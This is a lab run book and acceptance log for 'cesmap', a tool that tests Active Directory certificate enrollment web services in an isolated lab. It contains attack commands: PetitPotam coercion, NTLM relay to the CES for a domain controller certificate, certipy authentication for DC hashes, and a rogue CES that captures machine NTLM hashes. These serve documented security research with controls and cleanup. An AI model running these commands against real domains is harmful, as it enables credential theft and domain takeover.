# cesmap: lab run book

Live tests for T9/H15. The lab wave installs CEP and CES on CA01
(10.0.0.11, CA `LAB-CA01-CA`) with all three CES authentication bindings,
and uses SRV01 (10.0.0.12) as the client that gets redirected. DC01 is
10.0.0.10, KALI01 is 10.0.0.50.

Nothing here has been executed yet. Each step lists the command, the expected
result and the evidence to keep (`evidence/cesmap/<step>-*` (lab notes, not published)). When a step
passes, change `[ ]` to `[x]` and note the date (DD/MM/YYYY).

## 0. Lab preparation (Windows, on CA01)

- [ ] Install the role services. PowerShell, elevated:

  ```powershell
  Install-WindowsFeature ADCS-Cert-Enrollment -IncludeManagementTools
  ```

  `ADCS-Cert-Enrollment` is the role service bundle that provides
  `ADCS-Cert-Enrollment-Policy` (CEP) and `ADCS-Cert-Enrollment-Web-Service`
  (CES). `Install-AdcsEnrollmentPolicyWebService` and
  `Install-AdcsEnrollmentWebService` are the cmdlets; confirm the exact
  role-service names on the installed build with
  `Get-WindowsFeature ADCS-*` before installing, the bundle name differs
  between releases.

- [ ] Issue a web server certificate to CA01 (template `WebServer`, SAN
  `ca01.lab.local`) and use its thumbprint for every binding:

  ```powershell
  $cert = Get-ChildItem Cert:\LocalMachine\My | Where-Object { $_.Subject -like "*ca01.lab.local*" }
  Install-AdcsEnrollmentPolicyWebService -AuthenticationType Kerberos -SSLCertThumbprint $cert.Thumbprint
  Install-AdcsEnrollmentPolicyWebService -AuthenticationType UsernamePassword -SSLCertThumbprint $cert.Thumbprint
  Install-AdcsEnrollmentWebService -CAConfig "ca01.lab.local\LAB-CA01-CA" -AuthenticationType Kerberos -SSLCertThumbprint $cert.Thumbprint
  Install-AdcsEnrollmentWebService -CAConfig "ca01.lab.local\LAB-CA01-CA" -AuthenticationType UsernamePassword -SSLCertThumbprint $cert.Thumbprint
  ```

  The Certificate binding (`-AuthenticationType Certificate`) is optional here:
  it is the non-relayable one and only needs a client-auth certificate.

- [ ] Publish `Machine` and `DomainController` on the CA
  (`certutil -setcatemplates +Machine +DomainController`), and create or
  publish a template that alice can enroll in (for example a copy of `User`
  with alice in the Enroll ACE) plus a manager-approval template for the
  pending test (`CT_FLAG_PEND_ALL_REQUESTS`).

- [ ] Record the endpoint inventory:

  ```powershell
  Get-WebApplication -Site "Default Web Site" | Select-Object Path
  certutil -config "ca01.lab.local\LAB-CA01-CA" -enrollmentserverUrl
  ```

  Expected paths: `/ADPolicyProvider_CEP_Kerberos/service.svc/CEP`,
  `/ADPolicyProvider_CEP_UsernamePassword/service.svc/CEP`,
  `/LAB-CA01-CA_CES_Kerberos/service.svc/CES`,
  `/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES`,
  `/LAB-CA01-CA_CES_Certificate/service.svc/CES`. Keep the output as
  `01-endpoints.txt`; it is the reference for every URL below.

- [ ] On KALI01, trust nothing and set DNS: `ca01.lab.local`, `srv01.lab.local`,
  `dc01.lab.local` resolve to their IPs (`/etc/hosts` is enough for the client
  side; SRV01 must use the lab DNS).

## 1. CEP: anonymous disclosure and policy contents

```sh
cd cesmap
U=https://ca01.lab.local
./bin/cesmap policy --url $U/ADPolicyProvider_CEP_Kerberos/service.svc/CEP --raw | tee ~/ces/02-policy-kerberos-anon.txt
./bin/cesmap policy --url $U/ADPolicyProvider_CEP_UsernamePassword/service.svc/CEP --raw | tee ~/ces/02-policy-userpass-anon.txt
```

- [ ] Anonymous result recorded: either `HTTP 200` plus templates and CES
  URLs (disclosure) or `HTTP 401` plus the offered schemes. Exit code 3
  means 401, which is the expected hardened result.
- [ ] If 401, repeat with a machine identity and with alice:

  ```sh
  ./bin/cesmap policy --url $U/ADPolicyProvider_CEP_UsernamePassword/service.svc/CEP \
      --auth ntlm -u 'LAB\SRV01$' -p '<machine password>' --json | tee ~/ces/03-policy-ntlm.json
  ./bin/cesmap policy --url $U/ADPolicyProvider_CEP_Kerberos/service.svc/CEP --auth kerberos | tee ~/ces/03-policy-kerberos.txt
  ./bin/cesmap policy --url $U/ADPolicyProvider_CEP_UsernamePassword/service.svc/CEP \
      --auth wsse -u alice -p 'P@ssw0rd' --json | tee ~/ces/03-policy-wsse.json
  ```

- [ ] Compare the response with step 0: the `cAURI` list must contain the
  three CES URLs, `clientAuthentication` 2/4/8, and `enrollPermission` must
  be true for alice on the templates she can enroll in.
- [ ] Note whether `Machine`/`DomainController` templates appear in the
  anonymous response, and whether `autoEnroll` is true (that decides whether
  a client enrols without user interaction).

Evidence: `02-*.txt` (raw SOAP), `03-*.json`, plus one screenshot of the
terminal with the HTTP status and scheme list.

## 2. CES: issue, pending, refused

Use the UsernamePassword binding as alice first. `--cep-url` resolves the
template name to the OID the policy publishes.

- [ ] Issue a user certificate:

  ```sh
  ./bin/cesmap enroll \
      --url $U/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES \
      --template User --cep-url $U/ADPolicyProvider_CEP_UsernamePassword/service.svc/CEP \
      --generate --upn alice@lab.local --sid S-1-5-21-100-200-300-1105 \
      --auth wsse -u alice -p 'P@ssw0rd' --out ~/ces/alice.pfx | tee ~/ces/04-enroll-user.txt
  ```

  Expected: `HTTP 200`, `state=issued`, `issued certificates: 2` (leaf plus
  `LAB-CA01-CA`), `wrote ~/ces/alice.pfx`. Verify the PFX and the SAN:

  ```sh
  openssl pkcs12 -in ~/ces/alice.pfx -nodes -passin pass: | openssl x509 -noout -subject -ext subjectAltName
  ```

  Expected SAN: `othername: UPN:alice@lab.local` and
  `URI:tag:microsoft.com,2022-09-14:sid:S-1-5-21-100-200-300-1105`.
  This is the check that decides whether the SID URL form is accepted by the
  lab CA for strong mapping.

- [ ] Refusal: a template that is not published, then one alice cannot
  enroll in. Expected `state=denied` with `CERTSRV_E_UNSUPPORTED_CERT_TYPE`
  (0x80094800) and `CERTSRV_E_TEMPLATE_DENIED` (0x80094012) respectively.
  Record the exact fault string, it is publishable evidence of the mapping.

  ```sh
  ./bin/cesmap enroll --url $U/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES \
      --template NoSuchTemplate --generate --auth wsse -u alice -p 'P@ssw0rd' --out ~/ces/x.pfx | tee ~/ces/05-denied.txt
  ```

- [ ] Pending: use the manager-approval template. Expected `state=pending`
  and a RequestID. Keep the ID; approving in `certsrv.msc` afterwards is a
  separate check (query-token-status polling is not implemented and is noted
  in the README).

- [ ] Machine identity on the Kerberos binding, to prove the endpoint accepts
  a machine certificate request:

  ```sh
  ./bin/cesmap enroll --url $U/LAB-CA01-CA_CES_Kerberos/service.svc/CES \
      --template Machine --generate --auth kerberos --out ~/ces/srv01.pfx | tee ~/ces/06-enroll-machine.txt
  ```

  Running this needs a TGT for `SRV01$` (`kinit -k` on a domain host, or a
  ccache copied to KALI01). Expected `state=issued` and a SAN of
  `srv01.lab.local`.

- [ ] Negative control: an anonymous POST to the CES must be a 401, and the
  RST must not be processed. `--auth none` on the UsernamePassword binding.

## 3. enum-ad: URLs and who can rewrite them (H15 precondition)

```sh
./bin/cesmap enum-ad --dc-ip 10.0.0.10 -u alice -p 'P@ssw0rd' -d lab.local --json | tee ~/ces/07-enum-ad.json
```

- [ ] The decoded `msPKI-Enrollment-Servers` must match
  `certutil -enrollmentserverUrl` from step 0 field by field: priority, auth
  type, renewalOnly, URI, and the fifth field. This is the check that
  confirms (or corrects) the five-field layout in `ad.py`.
- [ ] `Certificate` binding present? Then an `authentication 8` entry exists.
- [ ] `writers` must list exactly the expected trustees: Enterprise Admins /
  Domain Admins with FullControl, and nobody else. Any unexpected principal
  with `WriteProperty(msPKI-Enrollment-Servers)` is the H15 precondition.
- [ ] Grant alice the attribute write as administrator (step 5), rerun, and
  confirm alice appears with `WriteProperty(msPKI-Enrollment-Servers)`.
  Then remove the grant and rerun (negative control).

Evidence: `07-enum-ad.json`, the certutil output from step 0, and the
`ldapsearch` equivalent for the object if a second decoder is wanted:

```sh
ldapsearch -H ldap://10.0.0.10 -Y GSSAPI -b "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=lab,DC=local" \
  "(objectClass=pKIEnrollmentService)" cn dNSHostName msPKI-Enrollment-Servers nTSecurityDescriptor
```

## 4. Relay to the CES (ESC8-equivalent over WS-Trust)

- [ ] Confirm the binding first: `curl -skI` on the CES URL must show
  `WWW-Authenticate: Negotiate` (Kerberos binding) and `NTLM` (UsernamePassword
  binding). Record both.

  ```sh
  curl -sk -X POST -H 'Content-Type: application/soap+xml' -d '' \
      $U/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES -D - -o /dev/null | head -20
  ```

- [ ] Start the relay on KALI01:

  ```sh
  sudo .venv/bin/python -m cesmap.relay.cesrelay \
      --target $U/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES \
      --template DomainController --listen-port 80 --lootdir ~/ces/loot
  ```

  Expected log: HTTP listener on 0.0.0.0:80, then on coercion
  `(HTTP): Authenticating connection ... SUCCESS`, `CES relay: prepared
  PKCS#10 ...`, `CESAttack: certificate for DC01.lab.local written to
  ~/ces/loot/DC01.lab.local.pfx`.

- [ ] Coerce (from KALI01, alice credentials):

  ```sh
  python3 PetitPotam.py -u alice -p 'P@ssw0rd' -d lab.local 10.0.0.50 10.0.0.10
  ```

  Expected: the victim authenticates to KALI01 and the DC certificate lands
  in the loot directory. Verify with `certipy auth -pfx ... -dc-ip
  10.0.0.10` (expect the DC TGT and NT hash) and check the SAN is
  `dc01.lab.local`.

- [ ] Kerberos-only control: repeat with
  `--target ..._CES_Kerberos/service.svc/CES`. Expected: the wrapper refuses
  up front (it detects `_CES_Kerberos`) or the client logs
  `endpoint offers Negotiate only ... not NTLM-relayable`. Record it; this is
  the answer to "is a Kerberos-only CES relay-safe".
- [ ] EPA control: set Extended Protection to `Required` on the CES
  application, repeat the coercion, expect the relay to fail at the
  authenticated POST (401/500) and note the exact status. Then set it back
  to `Off` (negative control).
- [ ] IIS log on CA01: `POST /LAB-CA01-CA_CES_UsernamePassword/service.svc/CES`
  401 then 200, `cs-username` = the coerced machine account. Security log:
  4624 type 3 NTLM from 10.0.0.50. Keep both.

## 5. Rogue CES (H15 full chain)

- [ ] Start the capture server on KALI01 (self-signed cert with
  `CN=kali01.lab.local`; SRV01 must be able to reach 443):

  ```sh
  sudo ./bin/cesmap rogue-server --listen 0.0.0.0:443 --cert ~/ces/rogue.pem \
      --key ~/ces/rogue.key --policy-name "ESC Enrollment Policy" --ca-name LAB-CA01-CA --out ~/ces/loot/rogue
  ```

- [ ] Local self-test before touching AD:

  ```sh
  ./bin/cesmap policy --url https://kali01.lab.local/ADPolicyProvider_CEP_Kerberos/service.svc/CEP --auth basic -u test -p test
  ```

  Expected: `HTTP 200`, the policy lists the templates and the CES URL is
  `https://kali01.lab.local:443/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES`,
  and `loot/rogue/basic-creds.txt` gains `test:test`.

- [ ] As administrator on DC01/CA01, grant alice write on the CA's
  `pKIEnrollmentService` object (dsacls or ADSI Edit, property
  `msPKI-Enrollment-Servers` only) and rewrite the URL list to the rogue
  server:

  ```sh
  certutil -config "ca01.lab.local\LAB-CA01-CA" \
    -enrollmentserverUrl https://kali01.lab.local/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES Username 1
  ```

  (The exact `certutil` subcommand spelling is from the Microsoft CES
  documentation and must be confirmed on the build; if it differs, set the
  attribute with ADSI Edit in the documented five-field format.)

- [ ] On SRV01 force a policy refresh and an auto-enrolment attempt:

  ```powershell
  certutil -pulse
  gpupdate /force
  Get-WinEvent -LogName "Microsoft-Windows-CertificateServicesClient-Lifecycle-System/Operational" -MaxEvents 20
  ```

  Expected: SRV01 contacts KALI01 and `loot/rogue/ntlm-hashes.txt` gains
  `SRV01$::LAB:...`. Record how long it took and whether a reboot was needed
  (H15 step 2 asks exactly this).

- [ ] Relay the captured hash to the real CES in the same run (or with
  `cesrelay` pointed at the real URL and the hash fed through a relay of your
  choice); the expected end state is a `SRV01$` certificate issued by the real
  CA. If hashcat cracking is used instead, record the time.

- [ ] Negative control: restore the original URL list (`certutil` with the
  original URL, or restore the attribute from the AD snapshot taken before
  step 5), `certutil -pulse` again, and confirm SRV01 stops contacting
  KALI01. Keep the diff of the attribute before/after.

- [ ] Cleanup: stop the rogue server, remove the write grant, confirm
  `cesmap enum-ad` no longer lists alice as a writer.

## 6. Evidence checklist

| Item | File | Status |
|---|---|---|
| Endpoint inventory | `01-endpoints.txt` + `certutil -enrollmentserverUrl` | [ ] |
| Anonymous policy result (200 or 401 + schemes) | `02-policy-*` | [ ] |
| Authenticated policy (NTLM, Kerberos, WSSE) | `03-policy-*` | [ ] |
| Issued user certificate and SAN | `04-enroll-user.txt`, `alice.pfx` | [ ] |
| Denied template (0x80094012 / 0x80094800) | `05-denied.txt` | [ ] |
| Pending request and RequestID | `06-pending.txt` | [ ] |
| Machine certificate on the Kerberos binding | `06-enroll-machine.txt`, `srv01.pfx` | [ ] |
| enum-ad URLs, decoded, matching certutil | `07-enum-ad.json` | [ ] |
| Relay: DC certificate + Certipy auth | `loot/DC01.lab.local.pfx`, auth output | [ ] |
| Relay log on CA01 (IIS + 4624) | `08-iis-ces.log`, `08-security-4624.txt` | [ ] |
| Rogue CES capture from SRV01 | `loot/rogue/ntlm-hashes.txt`, `captures.jsonl` | [ ] |
| Attribute before/after and restore | `09-ces-attr-diff.txt` | [ ] |

## Known gaps in the tool (fix after the first live run)

- `QueryTokenStatus` polling for pending requests is not implemented; a
  pending request is reported with its RequestID only.
- `enum-ad` uses ldap3 NTLM without signing/sealing; if the lab enforces
  LDAP signing on 389, use `--ldaps`. Kerberos LDAP needs a ccache and
  python-gssapi (both present on KALI01).
- The relay wrapper starts only the HTTP relay listener. Coercion paths that
  need SMB (WebDAV, some PrinterBug variants) still work because the victim
  connects to port 80 over WebDAV; if a target only speaks SMB, start stock
  `ntlmrelayx` with the same client/attack classes installed in the impacket
  tree (see README).

# Live acceptance, 02/12/2026 (wave 3 block 4)

The tool ran against the real CA01. Results replace the expectations above
where they differ; the checklist items are marked here rather than inline so
the original run book stays readable.

## What was executed

| Step | Command | Result |
|---|---|---|
| 1. CEP anonymous policy | `bin/cesmap policy --url https://ca01.lab.local/ADPolicyProvider_CEP_UsernamePassword/service.svc/CEP` | **HTTP 500**, WCF fault `InvalidSecurity` ("An error occurred when verifying security for the message"). Not a disclosure: the UsernamePassword CEP requires a WS-Security token even though IIS has anonymous enabled. |
| 1b. CEP authenticated | same URL `--auth wsse -u alice -p 'P@ssw0rd'` | **HTTP 200**, 17 templates, both CES URLs, `enrollPermission=True`. Policy layer live-confirmed. |
| 2. CES enroll (User) | `bin/cesmap enroll --url ..._CES_UsernamePassword/service.svc/CES --template User --cep-url ... --generate --upn alice@lab.local --auth wsse ...` | **denied**, `0x80092024`, CA 4888 request **121** with `Requester=LAB\alice` and `ProxyURI:https://ca01.lab.local/..._CES_UsernamePassword/...` (`04-enroll-user.txt`). Same for `--template ESC1-SAN`, request **122** (`04b-enroll-esc1.txt`). Request 120 is an earlier CES attempt by alice through the same endpoint, also denied with the same disposition (4886/4888 records 12828/12829 in `evidence/03-attacks/esc11/events/ca01/ca-events-key.xml`); no tool output file was kept for it. |
| 4. Relay to CES | `sudo python3 -m cesmap.relay.cesrelay --target https://ca01.lab.local/LAB-CA01-CA_CES_UsernamePassword/service.svc/CES --template Machine --listen-port 80 --lootdir ~/ces/loot` plus a WebDAV coercion of SRV01 | **does not relay**: `CES relay: endpoint answered 500 without a challenge (offered: none)`, `endpoint offers no NTLM`. Root cause in the next section. |
| 4b. Kerberos CES refuses NTLM | `curl -X POST -H 'Authorization: NTLM <type1>' https://ca01.lab.local/LAB-CA01-CA_CES_Kerberos/service.svc/CES` | **HTTP 401 with `WWW-Authenticate: Negotiate` only**. No NTLM challenge is ever offered. The `_CES_Kerberos` binding refuses NTLM. |

Evidence: `evidence/03-attacks/cesmap/ces/` (lab notes, not published) (`01-policy-anon.txt`,
`03-policy-wsse.txt`, `04-enroll-user.txt`, `04b-enroll-esc1.txt`,
`loot/cesrelay-run.log`).

## Correction to the authentication table in the README

The README says the UsernamePassword CES speaks "NTLM, Basic when enabled" and
is "the ESC8-equivalent path over WS-Trust". On this install that is wrong, and
the IIS configuration says why:

```
LAB-CA01-CA_CES_UsernamePassword          anon=True  windows=False basic=False
LAB-CA01-CA_CES_Kerberos                  anon=False windows=True  basic=False
ADPolicyProvider_CEP_UsernamePassword     anon=True  windows=False basic=False
ADPolicyProvider_CEP_Kerberos             anon=False windows=True  basic=False
```

The UsernamePassword vdirs are **anonymous at IIS level** by design: the
credential is a WS-Security UsernameToken inside the SOAP body
(UserNameOverTransport), not an HTTP authentication scheme. There is no NTLM
handshake to relay, which is why `cesrelay` sees a 500 fault instead of a 401
challenge. A relay attack against this binding is not possible on a default
install; the exploitable shape of H15 remains the *rogue* CEP/CES (credential
capture at an endpoint the attacker controls), not a relay to the real one.

If an administrator manually enables Windows Authentication and disables
anonymous on that vdir, the relay becomes relevant again; `cesrelay` will work
as written. That configuration should be its own check.

## Why the CES enrollment was denied

The CA answered 4888 with the right requester (`LAB\alice`) and the CES proxy
URI, so the identity propagation worked. The denial is at the CA policy module.
The relevant difference from the working wave 2B flow is the authentication
path: with Kerberos the CES impersonates the user to the CA (the user's own
Enroll right applies), with UsernamePassword the CES calls the CA as itself
(CA01$), and CA01$ has no Enroll right on these templates. That is the known
"the CES service account needs Enroll permission" requirement, and this lab was
never configured for it. `0x80092024` is the HRESULT this build returns; it is
not in the tool's code table (`codes.py` does not map it), hence "unmapped".

Follow-up for the H15 block: grant CA01$ Enroll on one template and repeat, to
separate "tool cannot enroll" from "CA delegation not configured".

## Tool fixes made during this block

1. **No output at all from `cesrelay`.** impacket's `LOG` object has no handler
   when the wrapper is not run through `ntlmrelayx.py`'s main, so every INFO and
   ERROR line was dropped (`python3 -c "from impacket import LOG; LOG.info('x')"`
   prints nothing). Fixed in `cesmap/relay/cesrelay.py` by calling
   `logging.basicConfig(...)` before any logging, at DEBUG when `--debug` is
   set. 42 tests still pass.
2. `bin/cesmap enroll` resolved the template from the CEP policy correctly; the
   `--upn`/`--sid` SAN construction was accepted by the CES (the denial is
   policy-side, not format-side). No change needed.

# Live acceptance, 03/12/2026 (wave 3 block 11, H15)

- Rogue CES served on `kali01.lab.local:8443` with a `WebServer` certificate
  issued by `LAB-CA01-CA` (Request 27), so the client trusts the TLS channel.
- `msPKI-Enrollment-Servers` rewritten to the two rogue URLs; after
  `iisreset` the real CEP returned them in its policy (`policy-rogue.txt`).
- SRV01, `LAB\alice`, `Get-Certificate -Url <real CEP> -Template User`:
  the client connected to 10.0.0.12 -> kali01:8443 five times and failed
  with `WS_E_SERVER_REQUIRES_NTLM_AUTH (0x803d001e)`. The rogue captured
  nothing from the client.
- Positive control: `curl --ntlm` from SRV01 captured a valid hashcat 5500
  line, so the endpoint works; the refusal is client-side.
- Negative control: attribute restored, `iisreset`, the same enrollment
  issued two certificates from the real CES and the rogue saw no traffic.
- Default writers of the attribute: Domain Admins (512), Enterprise Admins
  (519) and the CA's machine account (`LAB\CA01$`, RID 1106). No low-priv
  principal.
